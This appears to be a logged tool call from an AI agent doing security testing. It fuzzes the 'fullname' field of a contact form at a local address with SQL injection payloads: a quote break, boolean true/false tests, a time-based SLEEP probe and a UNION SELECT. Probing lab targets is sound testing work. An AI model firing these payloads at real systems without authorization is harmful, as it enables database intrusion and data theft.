# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":60,"max-requests":6,"method":"POST","packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: multipart/form-data; boundary=----X1\r\nConnection: close\r\n\r\n------X1\r\nContent-Disposition: form-data; name=\"fullname\"\r\n\r\n{{params(f)}}\r\n------X1\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\ne@t.com\r\n------X1\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n1\r\n------X1\r\nContent-Disposition: form-data; name=\"subject\"\r\n\r\ns\r\n------X1--\r\n","redirect-times":0,"timeout":25,"variables":{"f":["a","a'","a' AND '1'='1","a' AND '1'='2","a' AND SLEEP(3)-- -","a' UNION SELECT 1,2,3,4-- -"]}},"identifier":"probe_multipart_form"}
```

